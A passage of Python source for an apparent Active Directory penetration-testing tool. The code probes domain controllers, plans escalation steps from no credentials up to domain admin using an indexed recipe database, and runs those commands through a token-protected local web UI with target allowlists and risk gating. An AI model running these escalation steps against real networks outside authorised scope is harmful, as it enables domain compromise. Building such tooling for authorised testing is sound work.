            return (2, f"missing {Path(script).name}")
    if open_ports is not None:
        missing = [p for p in ports_needed(cmd) if p not in open_ports]
        if missing:
            return (1, "blocked: port " + ",".join(str(p) for p in missing))
    return (0, "ready")


@closes_connections
def cmd_validate(args):
    """Probe each ladder step against a DC and report what actually works."""
    dcs = split_targets(args.dc)
    if not dcs:
        raise SystemExit("validate needs --dc <ip>[,<ip>...]")
    states = [ladder_key(args.have)] if args.have else list(NEXT_STEPS)
    for state in states:
        if state not in NEXT_STEPS:
            raise SystemExit(unknown_state_message(args.have, NEXT_STEPS))
    conn = connect()
    blocked = 0
    payload = {"schema_version": JSON_SCHEMA_VERSION, "domain": args.domain,
               "dcs": []}
    for dc in dcs:
        open_ports = {p for p in PROBE_PORTS if port_open(dc, p, args.timeout)}
        dc_data = {"dc": dc, "ports": {str(p): p in open_ports for p in PROBE_PORTS},
                   "transitions": [], "ready": 0, "total": 0}
        if not args.json:
            print(f"DC {dc}" + (f"  domain={args.domain}" if args.domain else ""))
            print("  ports   " + "  ".join(
                f"{p} {'open' if p in open_ports else 'closed'}" for p in PROBE_PORTS))
            print()
        ready = total = 0
        for state in states:
            for target, _hint, recipes, example in NEXT_STEPS[state]:
                # shell steps land on a workstation, so only the tool is checked
                on_host = target.lower() == "shell" or state == "shell"
                recipe_cmds = []
                for name in recipes:
                    row = conn.execute(
                        "SELECT * FROM entries WHERE source = 'wadcoms' AND name = ?"
                        " COLLATE NOCASE", (name,)).fetchone()
                    tech = next((t for t in techs_for(conn, row["id"]) if t["command"]),
                                None) if row else None
                    if tech:
                        recipe_cmds.append(tech["command"].splitlines()[0])
                # same rule as the ladder: recipes written for this credential, else
                # the state-correct example
                want = VARIANT_TOKENS.get(state, [])
                fitted = [c for c in recipe_cmds
                          if not want or any(tok in c.lower() for tok in want)]
                candidates = fitted[:2] or [example]
                best = None
                for cmd in dict.fromkeys(candidates):
                    built = apply_target(resolve_command(cmd), args.domain, dc,
                                         dc if on_host else None)
                    rank, label = command_verdict(built, None if on_host else open_ports)
                    if best is None or rank < best[0]:
                        best = (rank, label, built)
                rank, label, built = best
                total += 1
                ready += 1 if rank == 0 else 0
                where = ("workstation" if on_host
                         else "ports " + ",".join(str(p) for p in ports_needed(built)))
                dc_data["transitions"].append({
                    "state": state, "target": target, "label": label,
                    "ready": rank == 0, "where": where, "command": built})
                if not args.json:
                    print(f"  {state:<9} -> {target:<9} {label:<26}{where}")
                blocked += 1 if rank else 0
        dc_data["ready"], dc_data["total"] = ready, total
        payload["dcs"].append(dc_data)
        if not args.json:
            print(f"\n  ready {ready}/{total} transitions on {dc}\n")
    if args.json:
        print(json.dumps(payload, indent=2))
    if blocked:
        raise SystemExit(1)


WEB_HTML = """<!doctype html>
<meta charset="utf-8"><title>adkit</title>
<style>
 body{font:14px/1.45 system-ui,sans-serif;margin:24px;max-width:1100px;background:#fafafa;color:#222}
 h1{font-size:20px;margin:0 0 12px} label{margin-right:6px} input{width:170px;padding:3px}
 select{padding:3px} button{padding:3px 8px;margin:2px}
 .step{border:1px solid #ddd;background:#fff;padding:8px;margin:8px 0;border-radius:6px}
 .cmd{font-family:ui-monospace,monospace;font-size:12px;background:#f0f0f0;padding:4px;margin:4px 0;word-break:break-all}
 pre{background:#111;color:#ddd;padding:12px;overflow:auto;max-height:340px;font-size:12px}
 .muted{color:#777}
</style>
<h1>adkit &mdash; guided ladder</h1>
<div>
 <label>domain <input id="domain" placeholder="sevenkingdoms.local"></label>
 <label>dc <input id="dc" placeholder="192.168.56.10"></label>
 <label>host <input id="host" placeholder="optional"></label>
</div>
<div style="margin-top:8px">
 <label>user <input id="user" placeholder="john"></label>
 <label>password <input id="password" placeholder="optional"></label>
 <label>hash <input id="hash" placeholder="NTLM hash"></label>
 <label>users file <input id="users_file" placeholder="users.txt"></label>
 <label>ccache <input id="ccache" placeholder="john.ccache"></label>
</div>
<div style="margin-top:8px">
 <label>have
 <select id="have">
  <option>no_creds</option><option>username</option><option>password</option><option>hash</option>
  <option>tgt</option><option>tgs</option><option>shell</option><option>pfx</option>
  <option>service_account</option><option>adcs</option><option>acl</option>
  <option>delegation</option><option>local_admin</option><option>trust</option>
  <option>domain_admin</option>
 </select></label>
 <button onclick="plan()">Plan next steps</button>
 <span id="state" class="muted"></span>
</div>
<div style="margin-top:8px">
 <label>search <input id="search" placeholder="kerberoast"></label>
 <button onclick="search()">Search</button>
 <button onclick="history()">History</button>
</div>
<div id="results"></div>
<div id="steps"></div>
<h3>output</h3>
<pre id="out">(nothing yet)</pre>
<script>
const TOKEN=new URLSearchParams(location.hash.slice(1)).get('token')||'';
if(TOKEN) history.replaceState(null,'',location.pathname);
function authHeaders(extra){return TOKEN?Object.assign({'X-ADKIT-Token':TOKEN},extra||{}):(extra||{})}
function q(id){return document.getElementById(id).value.trim()}
function params(){return new URLSearchParams({have:q('have'),domain:q('domain'),dc:q('dc'),host:q('host'),
  user:q('user'),password:q('password'),hash:q('hash'),users_file:q('users_file'),ccache:q('ccache')})}
async function plan(nextState){
  if(nextState){document.getElementById('have').value=nextState}
  const r=await fetch('/api/next?'+params(),{headers:authHeaders()});
  const data=await r.json();
  const box=document.getElementById('steps'); box.replaceChildren();
  if(data.error){box.textContent=data.error;return}
  document.getElementById('state').textContent='state: '+data.state;
  for(const step of data.steps){
    const div=document.createElement('div'); div.className='step';
    const heading=document.createElement('b'); heading.textContent=String(step.target||'');
    div.appendChild(heading);
    div.appendChild(document.createTextNode(' — '+String(step.hint||'')));
    if(step.missing&&step.missing.length){
      const missing=document.createElement('span'); missing.className='muted';
      missing.textContent=' (needs '+step.missing.map(String).join(', ')+')';
      div.appendChild(missing);
    }
    for(const cmd of step.commands){
      const row=document.createElement('div');
      const pre=document.createElement('div'); pre.className='cmd'; pre.textContent=cmd;
      const b=document.createElement('button'); b.textContent='Run';
      b.onclick=()=>run(cmd,data.state,step.target);
      row.appendChild(pre); row.appendChild(b); div.appendChild(row);
    }
    box.appendChild(div);
  }
}
async function search(){
  const q=document.getElementById('search').value.trim(); if(!q) return;
  const r=await fetch('/api/search?q='+encodeURIComponent(q),{headers:authHeaders()});
  const data=await r.json(); const box=document.getElementById('results'); box.replaceChildren();
  if(data.error){box.textContent=data.error;return}
  for(const item of data.results){
    const div=document.createElement('div'); div.className='step';
    const heading=document.createElement('b'); heading.textContent=String(item.name||'');
    const source=document.createElement('span'); source.className='muted';
    source.textContent=' ['+String(item.source||'')+']';
    const description=document.createElement('p'); description.textContent=String(item.description||'');
    div.appendChild(heading); div.appendChild(source); div.appendChild(description);
    box.appendChild(div);
  }
}
async function history(){
  const r=await fetch('/api/history',{headers:authHeaders()});
  const data=await r.json(); const box=document.getElementById('results'); box.replaceChildren();
  if(data.error){box.textContent=data.error;return}
  for(const item of data.sessions){
    const div=document.createElement('div'); div.className='step';
    const heading=document.createElement('b'); heading.textContent=String(item.id||'');
    const state=document.createElement('span'); state.className='muted';
    state.textContent=' '+String(item.state||'')+' -> '+String(item.goal||'');
    const details=document.createElement('div');
    details.textContent=String(item.domain||'')+' @ '+String(item.dc||'')+' ';
    const updated=document.createElement('span'); updated.className='muted';
    updated.textContent=String(item.updated||'');
    details.appendChild(updated); div.appendChild(heading); div.appendChild(state); div.appendChild(details);
    box.appendChild(div);
  }
}
async function run(cmd,state,target){
  const out=document.getElementById('out'); out.textContent='running: '+cmd+'\\n';
  const r=await fetch('/api/run',{method:'POST',headers:authHeaders({'Content-Type':'application/json'}),
    body:JSON.stringify({cmd:cmd,have:state,domain:q('domain'),dc:q('dc'),host:q('host'),
      user:q('user'),password:q('password'),hash:q('hash'),users_file:q('users_file'),ccache:q('ccache')})});
  const data=await r.json();
  if(data.error){out.textContent='error: '+data.error;return}
  out.textContent=cmd+'\\n\\n'+data.output+'\\n\\n'+
    (Object.keys(data.evidence).length?('evidence: '+JSON.stringify(data.evidence)):'no evidence parsed');
  if(data.next && data.next!==state){plan(data.next)}
}
plan();
</script>
"""


WEB_VALUE_KEYS = ("user", "password", "hash", "users_file", "ccache", "pfx")


WEB_MAX_BODY = 64 * 1024
WEB_LOOPBACK = {"127.0.0.1", "localhost", "::1"}


def web_origin_allowed(origin: str | None, bind: str) -> bool:
    """Reject browser POSTs from another site.

    Requests without an Origin (curl, tests) are allowed; browsers set it on
    cross-site POSTs. A same-origin page sends either the loopback host or the
    configured bind address.
    """
    if not origin:
        return True
    try:
        host = urlparse(origin).hostname or ""
    except ValueError:
        return False
    return host in WEB_LOOPBACK or host == bind


def web_token_ok(expected: str | None, provided: str | None) -> bool:
    if not expected:
        return True
    return bool(provided) and hmac.compare_digest(str(provided), str(expected))


def web_history(limit: int = 10) -> dict:
    sessions = []
    for path in list_sessions()[-max(1, min(limit, 50)):][::-1]:
        try:
            data = json.loads(path.read_text())
        except (OSError, ValueError):
            continue
        values = data.get("values") or {}
        sessions.append({"id": data.get("id") or path.stem,
                         "state": data.get("state"), "goal": data.get("goal"),
                         "updated": data.get("updated"),
                         "domain": values.get("domain"),
                         "dc": values.get("dc"),
                         "artifacts": sorted((data.get("artifacts") or {}).keys())})
    return {"schema_version": JSON_SCHEMA_VERSION, "sessions": sessions}


@closes_connections
def web_search(query: str, limit: int = 10) -> dict:
    conn = connect()
    args = SimpleNamespace(query=query or None, source=None, platform=None,
                           kind=None, context=None, mitre=None, have=None,
                           service=None, attack=None, exact=False, sort="rank")
    rows = query_rows(conn, args)
    results = [{"id": r["id"], "source": r["source"], "name": r["name"],
                "platform": r["platform"], "description": r["description"],
                "provenance": lookup_source_provenance(conn, r["source"])}
               for r in rows[:max(1, min(limit, 50))]]
    conn.close()
    return {"schema_version": JSON_SCHEMA_VERSION, "count": len(rows),
            "results": results}


def web_plan(have, domain, dc, host, service=None, values=None):
    values = values or {}
    _text, steps = print_ladder(have, service, domain=domain, dc=dc, host=host, quiet=True)
    out = []
    for step in steps:
        commands, missing = [], set()
        for cmd in step["commands"]:
            filled, miss = fill_vars(cmd, values)
            commands.append(filled)
            missing.update(miss)
        out.append({"target": step["target"], "hint": step["hint"],
                    "commands": commands, "missing": sorted(missing),
                    "recipes": step["recipes"], "more": step["more"],
                    "risk": step.get("risk", "read")})
    return {"state": ladder_key(have), "steps": out}


def cmd_web(args):
    """Small local browser UI: choose what you hold, run the next step."""
    scopes = parse_scopes(args.targets)
    if not scopes:
        raise SystemExit("web command execution requires an explicit --targets allowlist")
    if args.bind not in WEB_LOOPBACK and args.bind != "127.0.0.1" and not args.token:
        raise SystemExit("non-loopback web binding requires an authentication token")
    import urllib.parse
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

    class Handler(BaseHTTPRequestHandler):
        def log_message(self, *_args):
            pass

        def _send(self, code, body, ctype="application/json"):
            data = body.encode()
            self.send_response(code)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(data)))
            self.send_header("X-Content-Type-Options", "nosniff")
            self.send_header("Cache-Control", "no-store")
            self.send_header("X-Content-Type-Options", "nosniff")
            self.send_header("X-Frame-Options", "DENY")
            self.send_header("Referrer-Policy", "no-referrer")
            self.end_headers()
            self.wfile.write(data)

        def _authorized(self) -> bool:
            origin = self.headers.get("Origin")
            if not web_origin_allowed(origin, args.bind):
                self._send(403, json.dumps({"error": "origin not allowed"}))
                return False
            provided = self.headers.get("X-ADKIT-Token")
            if not web_token_ok(args.token, provided):
                self._send(401, json.dumps({"error": "token required"}))
                return False
            return True

        def _plan(self, query):
            params = {k: (v[0] if v else "") for k, v in
                      urllib.parse.parse_qs(query).items()}
            values = {k: params[k] for k in WEB_VALUE_KEYS if params.get(k)}
            return web_plan(params.get("have") or "no_creds", params.get("domain"),
                            params.get("dc"), params.get("host"),
                            params.get("service"), values)

        def do_GET(self):
            url = urllib.parse.urlparse(self.path)
            if url.path == "/":
                return self._send(200, WEB_HTML, "text/html; charset=utf-8")
            if url.path == "/api/next":
                if not self._authorized():
                    return None
                try:
                    return self._send(200, json.dumps(self._plan(url.query)))
                except SystemExit as exc:
                    return self._send(400, json.dumps({"error": str(exc)}))
            if url.path == "/api/history":
                if not self._authorized():
                    return None
                return self._send(200, json.dumps(web_history()))
            if url.path == "/api/search":
                if not self._authorized():
                    return None
                params = {k: (v[0] if v else "") for k, v in
                          urllib.parse.parse_qs(url.query).items()}
                try:
                    limit = int(params.get("limit") or 10)
                except ValueError:
                    limit = 10
                try:
                    return self._send(200, json.dumps(
                        web_search(params.get("q") or "", limit)))
                except SystemExit as exc:
                    return self._send(400, json.dumps({"error": str(exc)}))
            return self._send(404, json.dumps({"error": "not found"}))

        def do_POST(self):
            url = urllib.parse.urlparse(self.path)
            if url.path != "/api/run":
                return self._send(404, json.dumps({"error": "not found"}))
            if not self._authorized():
                return None
            ctype = (self.headers.get("Content-Type") or "").split(";", 1)[0].strip()
            if ctype != "application/json":
                return self._send(415, json.dumps({"error": "JSON body required"}))
            try:
                length = int(self.headers.get("Content-Length") or 0)
            except ValueError:
                return self._send(400, json.dumps({"error": "bad content length"}))
            if length <= 0 or length > WEB_MAX_BODY:
                return self._send(413, json.dumps({"error": "request body too large"}))
            try:
                payload = json.loads(self.rfile.read(length) or b"{}")
            except (ValueError, json.JSONDecodeError):
                return self._send(400, json.dumps({"error": "invalid JSON"}))
            if not isinstance(payload, dict):
                return self._send(400, json.dumps({"error": "JSON object required"}))
            cmd = (payload.get("cmd") or "").strip()
            query = urllib.parse.urlencode({
                "have": payload.get("have") or "no_creds",
                "domain": payload.get("domain") or "",
                "dc": payload.get("dc") or "",
                "host": payload.get("host") or "",
                **{k: payload.get(k) or "" for k in WEB_VALUE_KEYS},
            })
            plan = self._plan(query)
            allowed = {c: step for step in plan["steps"] for c in step["commands"]}
            if cmd not in allowed:
                return self._send(400, json.dumps(
                    {"error": "command is not in the current plan"}))
            step = allowed[cmd]
            if not risk_allowed(step.get("risk", "read"), False, args.allow_changes):
                return self._send(403, json.dumps(
                    {"error": f"{step['risk']} step blocked; start web with --allow-changes"}))
            scopes = parse_scopes(args.targets)
            violation = scope_violation(payload.get("domain"),
                                        [payload.get("dc"), payload.get("host")],
                                        [cmd], scopes)
            if violation:
                return self._send(403, json.dumps(
                    {"error": f"{violation} is outside --targets"}))
            refused = command_policy_violation(cmd)
            if refused:
                return self._send(403, json.dumps(
                    {"error": f"blocked by command policy: {refused}"}))
            try:
                output = run_command(cmd, args.timeout)
            except subprocess.TimeoutExpired:
                return self._send(504, json.dumps({"error": "timed out"}))
            evidence = parse_evidence(output)
            return self._send(200, json.dumps({
                "output": tail_lines(output, 80),
                "evidence": evidence,
                "next": state_from_evidence(evidence, plan["state"]),
            }))

    server = ThreadingHTTPServer((args.bind, args.port), Handler)
    if args.bind not in WEB_LOOPBACK and args.bind != "127.0.0.1":
        print(f"warning: binding {args.bind}; the API can run ladder commands. "
              "Use a token and a trusted network.", file=sys.stderr)
    print(f"adkit web on http://{args.bind}:{args.port}  (Ctrl-C to stop)")
    if args.token:
        print(f"  open http://{args.bind}:{args.port}/#token=<your token>")
    if not args.allow_changes:
        print("  write/privilege steps are blocked; add --allow-changes to enable them")

    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass


def cmd_widget(args):
    shell = args.shell or Path(os.environ.get("SHELL", "/bin/bash")).name
    if "powershell" in shell or "pwsh" in shell:
        template = WIDGET_POWERSHELL
    elif "zsh" in shell:
        template = WIDGET_ZSH
    else:
        template = WIDGET_BASH
    print(template.replace("{{PY}}", shlex.quote(sys.executable))
                  .replace("{{SCRIPT}}", shlex.quote(str(Path(__file__).resolve()))), end="")


@closes_connections
def cmd_facets(args):
    conn = connect()
    kinds = [args.kind] if args.kind else ["items", "services", "attacks"]
    payload = []
    for kind in kinds:
        rows = conn.execute(
            "SELECT * FROM facets WHERE fkind = ? ORDER BY key", (kind,)
        ).fetchall()
        payload.extend({"kind": kind, "key": row["key"], "label": row["label"],
                        "description": row["description"]} for row in rows)
        if args.json:
            continue
        print(f"== {kind} ({len(rows)}) ==")
        for row in rows:
            print(f"  {row['key']:<22} {clip(row['description'], 100)}")
        print()
    if args.json:
        print(json.dumps({"schema_version": JSON_SCHEMA_VERSION,
                          "facets": payload}, indent=2))


@closes_connections
def cmd_stats(args):
    conn = connect()
    meta = dict(conn.execute("SELECT key, value FROM meta").fetchall())
    sources = []
    for row in conn.execute(
        "SELECT source, COUNT(*) n FROM entries GROUP BY source ORDER BY source"
    ):
        techs = conn.execute(
            "SELECT COUNT(*) FROM techniques t JOIN entries e ON e.id = t.entry_id"
            " WHERE e.source = ?", (row["source"],)
        ).fetchone()[0]
        sources.append({"source": row["source"], "entries": row["n"],
                        "techniques": techs})
    kinds = [{"kind": row["kind"], "count": row["n"]} for row in conn.execute(
        "SELECT kind, COUNT(*) n FROM techniques WHERE kind != ''"
        " GROUP BY kind ORDER BY n DESC LIMIT 10")]
    total_entries = conn.execute("SELECT COUNT(*) FROM entries").fetchone()[0]
    total_techs = conn.execute("SELECT COUNT(*) FROM techniques").fetchone()[0]
    if args.json:
        print(json.dumps({
            "schema_version": JSON_SCHEMA_VERSION,
            "index": str(DB), "meta": meta, "sources": sources,
            "total": {"entries": total_entries, "techniques": total_techs},
            "top_kinds": kinds,
        }, indent=2))
        return
    print(f"index: {DB}")
    print(f"schema: {meta.get('schema_version', 'legacy')}")
    print(f"built: {meta.get('built_at', 'unknown')}")
    print(f"commits: {meta.get('commits', '{}')}\n")
    for row in sources:
        print(f"  {row['source']:<10} {row['entries']:>4} entries  "
              f"{row['techniques']:>5} techniques")
    print(f"\n  {'total':<10} {total_entries:>4} entries  {total_techs:>5} techniques")
    print("\ntop technique kinds:")
    for row in kinds:
        print(f"  {row['count']:>5}  {row['kind']}")


OFFLINE_BUNDLE_FORMAT = "adkit-offline-index"
OFFLINE_BUNDLE_VERSION = 1
OFFLINE_IMPORT_MAX_BYTES = 512 * 1024 * 1024
OFFLINE_IMPORT_MAX_ENTRIES = 250_000
OFFLINE_IMPORT_MAX_TECHNIQUES = 2_000_000
OFFLINE_IMPORT_MAX_JSON_DEPTH = 64
OFFLINE_IMPORT_MAX_JSON_NODES = 8_000_000
_SHA256_RE = re.compile(r"^[0-9a-f]{64}$")
_GIT_OBJECT_RE = re.compile(r"^[0-9a-f]{40}$")


def _canonical_json(value: dict) -> bytes:
    return json.dumps(value, sort_keys=True, separators=(",", ":"),
                      ensure_ascii=False, allow_nan=False).encode("utf-8")


def _unique_json_object(pairs):
    result = {}
    for key, value in pairs:
        if key in result:
            raise ValueError(f"duplicate JSON object key: {key}")
        result[key] = value
    return result


def _validate_json_complexity(value) -> None:
    """Bound nested JSON traversal before canonicalization or schema validation."""
    stack = [(iter((value,)), 0)]
    nodes = 0
    while stack:
        iterator, depth = stack[-1]
        try:
            item = next(iterator)
        except StopIteration:
            stack.pop()
            continue
        nodes += 1
        if nodes > OFFLINE_IMPORT_MAX_JSON_NODES:
            raise ValueError("offline bundle JSON exceeds the structural node limit")
        if isinstance(item, dict):
            if depth >= OFFLINE_IMPORT_MAX_JSON_DEPTH:
                raise ValueError("offline bundle JSON exceeds the nesting depth limit")
            stack.append((iter(item.values()), depth + 1))
        elif isinstance(item, list):
            if depth >= OFFLINE_IMPORT_MAX_JSON_DEPTH:
                raise ValueError("offline bundle JSON exceeds the nesting depth limit")
            stack.append((iter(item), depth + 1))


def _bundle_string(value, field_name: str, maximum: int,
                   allow_empty: bool = True) -> str:
    if not isinstance(value, str) or len(value) > maximum:
        raise ValueError(f"invalid {field_name}: expected a string up to {maximum} characters")
    if not allow_empty and not value.strip():
        raise ValueError(f"invalid {field_name}: value must not be empty")
    if "\x00" in value:
        raise ValueError(f"invalid {field_name}: NUL bytes are not accepted")
    return value


def _validate_source_manifest(manifest) -> dict:
    if not isinstance(manifest, list) or len(manifest) != len(REPOS):
        raise ValueError("source manifest must contain exactly one record per supported source")
    validated = {}
    for item in manifest:
        if not isinstance(item, dict):
            raise ValueError("source manifest records must be objects")
        name = item.get("name")
        if not isinstance(name, str) or name not in REPOS or name in validated:
            raise ValueError("source manifest contains an unknown or duplicate source")
        if item.get("source_url") != REPOS[name]:
            raise ValueError(f"source URL does not match the configured upstream for {name}")
        revision = item.get("revision")
        if not isinstance(revision, str) or not (
            revision == "unknown" or _GIT_OBJECT_RE.fullmatch(revision)
        ):
            raise ValueError(f"invalid source revision for {name}")
        digest = item.get("content_digest")
        if not isinstance(digest, str) or not (
            digest == "unavailable" or _GIT_OBJECT_RE.fullmatch(digest)
            or _SHA256_RE.fullmatch(digest)
        ):
            raise ValueError(f"invalid source content digest for {name}")
        retrieved_at = item.get("retrieved_at")
        if not isinstance(retrieved_at, str):
            raise ValueError(f"invalid source retrieval timestamp for {name}")
        try:
            parsed_retrieved_at = datetime.fromisoformat(retrieved_at.replace("Z", "+00:00"))
            if parsed_retrieved_at.tzinfo is None or parsed_retrieved_at.utcoffset() is None:
                raise ValueError("timestamp must include a timezone")
        except ValueError as exc:
            raise ValueError(f"invalid source retrieval timestamp for {name}") from exc
        license_meta = item.get("license_metadata")
        if not isinstance(license_meta, dict) or license_meta.get("status") not in (
            "recorded", "not-found"
        ) or not isinstance(license_meta.get("files"), list):
            raise ValueError(f"invalid license metadata for {name}")
        if license_meta["status"] == "recorded" and not license_meta["files"]:
            raise ValueError(f"recorded license metadata has no files for {name}")
        if license_meta["status"] == "not-found" and license_meta["files"]:
            raise ValueError(f"not-found license metadata contains files for {name}")
        for license_file in license_meta["files"]:
            if not isinstance(license_file, dict):
                raise ValueError(f"invalid license file record for {name}")
            path = _bundle_string(license_file.get("path"), "license path", 2048, False)
            if path.startswith("/") or "\\" in path or any(
                part in ("", ".", "..") for part in path.split("/")
            ):
                raise ValueError(f"unsafe license path in source manifest for {name}")
            if not isinstance(license_file.get("sha256"), str) or not _SHA256_RE.fullmatch(
                license_file["sha256"]
            ):
                raise ValueError(f"invalid license digest for {name}")
        validated[name] = item
    if set(validated) != set(REPOS):
        raise ValueError("source manifest is missing one or more supported sources")
    return validated



def _read_signing_key(path: str | Path, *, private: bool):
    """Load a bounded Ed25519 PEM key without following symlinks."""
    try:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric.ed25519 import (
            Ed25519PrivateKey,
            Ed25519PublicKey,
        )
    except ImportError as exc:
        raise ValueError("offline bundle signing requires the 'security' extra") from exc
    import stat
    key_path = Path(path).expanduser()
    if key_path.is_symlink():
        raise ValueError("signing key paths must not be symbolic links")
    open_flags = os.O_RDONLY | getattr(os, "O_NOFOLLOW", 0)
    # Opening a FIFO for reading can block before fstat() gets a chance to
    # reject the non-regular file. O_NONBLOCK keeps special-file rejection
    # bounded; it has no effect on ordinary regular-file reads.
    open_flags |= getattr(os, "O_NONBLOCK", 0)
    descriptor = os.open(key_path, open_flags)
    try:
        info = os.fstat(descriptor)
        if not stat.S_ISREG(info.st_mode) or info.st_size > 65536:
            raise ValueError("signing key must be a regular file no larger than 64 KiB")
        if private and os.name == "posix" and info.st_mode & 0o077:
            raise ValueError("private signing key permissions must be owner-only")
        chunks = bytearray()
        while True:
            chunk = os.read(descriptor, min(8192, 65537 - len(chunks)))
            if not chunk:
                break
            chunks.extend(chunk)
            if len(chunks) > 65536:
                raise ValueError("signing key exceeds the 64 KiB limit")
        raw = bytes(chunks)
    finally:
        os.close(descriptor)
    if private:
        key = serialization.load_pem_private_key(raw, password=None)
        if not isinstance(key, Ed25519PrivateKey):
            raise ValueError("signing key must be Ed25519")
        return key
    key = serialization.load_pem_public_key(raw)
    if not isinstance(key, Ed25519PublicKey):
        raise ValueError("trusted signing key must be Ed25519")
    return key


def _bundle_key_id(public_key) -> str:
    from cryptography.hazmat.primitives import serialization
    raw = public_key.public_bytes(
        encoding=serialization.Encoding.Raw,
        format=serialization.PublicFormat.Raw,
    )
    return hashlib.sha256(raw).hexdigest()[:16]


def _sign_offline_payload(payload: dict, private_key_path: str | Path) -> dict:
    import base64
    private_key = _read_signing_key(private_key_path, private=True)
    return {
        "algorithm": "Ed25519",
        "key_id": _bundle_key_id(private_key.public_key()),
        "signature": base64.b64encode(private_key.sign(_canonical_json(payload))).decode("ascii"),
    }


def _verify_offline_bundle_signature(bundle: dict, trusted_public_key_paths=None) -> None:
    import base64
    signature_record = bundle.get("bundle_signature")
    if trusted_public_key_paths is None:
        trusted_paths = []
    else:
        if isinstance(trusted_public_key_paths, (str, bytes, bytearray)):
            raise ValueError("trusted signing keys must be an iterable of paths, not a string")
        try:
            import itertools
            trusted_paths = list(itertools.islice(iter(trusted_public_key_paths), 17))
        except TypeError as exc:
            raise ValueError("trusted signing keys must be an iterable of paths") from exc
    if signature_record is None:
        if trusted_paths:
            raise ValueError("trusted signing keys were supplied but the bundle is unsigned")
        return
    if not isinstance(signature_record, dict) or signature_record.get("algorithm") != "Ed25519":
        raise ValueError("offline bundle signature metadata is invalid")
    if not trusted_paths or len(trusted_paths) > 16:
        raise ValueError("a signed offline bundle requires 1 to 16 trusted public keys")
    key_id = signature_record.get("key_id")
    signature_text = signature_record.get("signature")
    if not isinstance(key_id, str) or not re.fullmatch(r"[0-9a-f]{16}", key_id):
        raise ValueError("offline bundle signing key identifier is invalid")
    if not isinstance(signature_text, str) or len(signature_text) > 256:
        raise ValueError("offline bundle signature is invalid")
    trusted = {}
    for key_path in trusted_paths:
        key = _read_signing_key(key_path, private=False)
        identifier = _bundle_key_id(key)
        if identifier in trusted:
            raise ValueError("duplicate trusted signing key")
        trusted[identifier] = key
    key = trusted.get(key_id)
    if key is None:
        raise ValueError("offline bundle signer is not in the trusted key set")
    payload = {
        name: value for name, value in bundle.items()
        if name not in ("bundle_sha256", "bundle_signature")
    }
    try:
        signature_bytes = base64.b64decode(signature_text, validate=True)
    except (ValueError, base64.binascii.Error) as exc:
        raise ValueError("offline bundle signature is invalid") from exc
    if len(signature_bytes) != 64 or base64.b64encode(signature_bytes).decode("ascii") != signature_text:
        raise ValueError("offline bundle signature is invalid")
    try:
        key.verify(signature_bytes, _canonical_json(payload))
    except Exception as exc:
        raise ValueError("offline bundle signature verification failed") from exc


def _validate_offline_bundle(bundle: dict, trusted_public_key_paths=None) -> tuple[list, dict, dict]:
    _validate_json_complexity(bundle)
    if not isinstance(bundle, dict) or bundle.get("format") != OFFLINE_BUNDLE_FORMAT:
        raise ValueError("unsupported offline bundle format")
    if bundle.get("format_version") != OFFLINE_BUNDLE_VERSION:
        raise ValueError("unsupported offline bundle version")
    if bundle.get("schema_version") != SCHEMA_VERSION:
        raise ValueError("offline bundle schema version is not supported")
    checksum = bundle.get("bundle_sha256")
    if not isinstance(checksum, str) or not _SHA256_RE.fullmatch(checksum):
        raise ValueError("offline bundle checksum is missing or malformed")
    payload = {key: value for key, value in bundle.items() if key != "bundle_sha256"}
    actual_checksum = hashlib.sha256(_canonical_json(payload)).hexdigest()
    if not hmac.compare_digest(checksum, actual_checksum):
        raise ValueError("offline bundle checksum verification failed")
    _verify_offline_bundle_signature(bundle, trusted_public_key_paths)
    exported_at = bundle.get("exported_at")
    if not isinstance(exported_at, str):
        raise ValueError("offline bundle export timestamp is invalid")
    try:
        parsed_exported_at = datetime.fromisoformat(exported_at.replace("Z", "+00:00"))
        if parsed_exported_at.tzinfo is None or parsed_exported_at.utcoffset() is None:
            raise ValueError("timestamp must include a timezone")
    except ValueError as exc:
        raise ValueError("offline bundle export timestamp is invalid") from exc
    manifest = _validate_source_manifest(bundle.get("source_manifest"))
    entries = bundle.get("entries")
    if not isinstance(entries, list) or len(entries) > OFFLINE_IMPORT_MAX_ENTRIES:
        raise ValueError("offline bundle entries are missing or exceed the import limit")
    clean_entries = []
    total_techniques = 0
    for index, entry in enumerate(entries):
        if not isinstance(entry, dict):
            raise ValueError(f"entry {index} must be an object")
        source = _bundle_string(entry.get("source"), "entry source", 128, False)
        name = _bundle_string(entry.get("name"), "entry name", 512, False)
        platform_name = _bundle_string(entry.get("platform", ""), "platform", 128)
        description = _bundle_string(entry.get("description", ""), "description", 20_000)
        meta = entry.get("meta", {})
        provenance = entry.get("provenance")
        if not isinstance(meta, dict):
            raise ValueError(f"entry {index} metadata must be an object")
        if source in REPOS:
            if provenance != manifest[source]:
                raise ValueError(f"entry {index} provenance does not match the source manifest")
        elif provenance is not None:
            raise ValueError(f"local plugin entry {index} must not claim upstream provenance")
        techniques = entry.get("techniques")
        if not isinstance(techniques, list):
            raise ValueError(f"entry {index} techniques must be a list")
        total_techniques += len(techniques)
        if total_techniques > OFFLINE_IMPORT_MAX_TECHNIQUES:
            raise ValueError("offline bundle exceeds the technique import limit")
        clean_techniques = []
        for technique_index, technique in enumerate(techniques):
            if not isinstance(technique, dict):
                raise ValueError(f"entry {index} technique {technique_index} must be an object")
            clean_techniques.append({
                "kind": _bundle_string(technique.get("kind", ""), "technique kind", 512),
                "command": _bundle_string(technique.get("command", ""), "technique command", 100_000),
                "notes": _bundle_string(technique.get("notes", ""), "technique notes", 20_000),
                "contexts": _bundle_string(technique.get("contexts", ""), "technique contexts", 4096),
                "mitre": _bundle_string(technique.get("mitre", ""), "technique MITRE mapping", 4096),
                "variants": technique.get("variants", {}),
            })
            if not isinstance(clean_techniques[-1]["variants"], dict):
                raise ValueError(f"entry {index} technique variants must be an object")
        clean_entries.append({
            "source": source, "name": name, "platform": platform_name,
            "description": description, "meta": meta, "techniques": clean_techniques,
        })
    return clean_entries, manifest, {
        "exported_at": exported_at,
        "bundle_sha256": checksum,
        "total_techniques": total_techniques,
    }


@closes_connections
def cmd_export(args):
    conn = connect()
    meta = dict(conn.execute("SELECT key, value FROM meta").fetchall())
    try:
        source_manifest = _validate_source_manifest(
            json.loads(meta.get("source_manifest", "[]"))
        )
    except (ValueError, TypeError) as exc:
